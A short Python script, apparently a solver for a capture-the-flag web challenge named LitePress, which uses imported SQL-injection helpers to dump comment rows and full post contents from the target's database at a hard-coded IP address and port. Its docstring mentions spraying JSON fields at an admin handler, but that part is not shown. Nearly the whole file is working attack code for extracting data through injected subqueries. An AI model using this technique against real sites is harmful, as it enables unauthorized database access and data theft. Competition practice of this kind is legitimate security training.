# -*- coding: utf-8 -*-
"""Dump all comments + full post bodies; then spray subrequest-level JSON fields at admin handler."""
import requests, urllib3, json, re, sys
urllib3.disable_warnings()
sys.path.insert(0, r"D:\桌面\笔记\src\isctf\web\LitePress")
from sq import blob, scalar, union

BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})

print("=== comments ===")
for i in range(1, 6):
    row = [blob("(select %s from comments where id=%d)" % (c, i)) for c in ("author", "body", "post_id", "created_at")]
    if row[0] is None:
        break
    print(i, row)

print()
print("=== posts full ===")
for i in range(1, 7):
    t = blob("(select title from posts where id=%d)" % i)
    c = blob("(select content from posts where id=%d)" % i)
    print("--- id", i, "|", t)
    print(c)
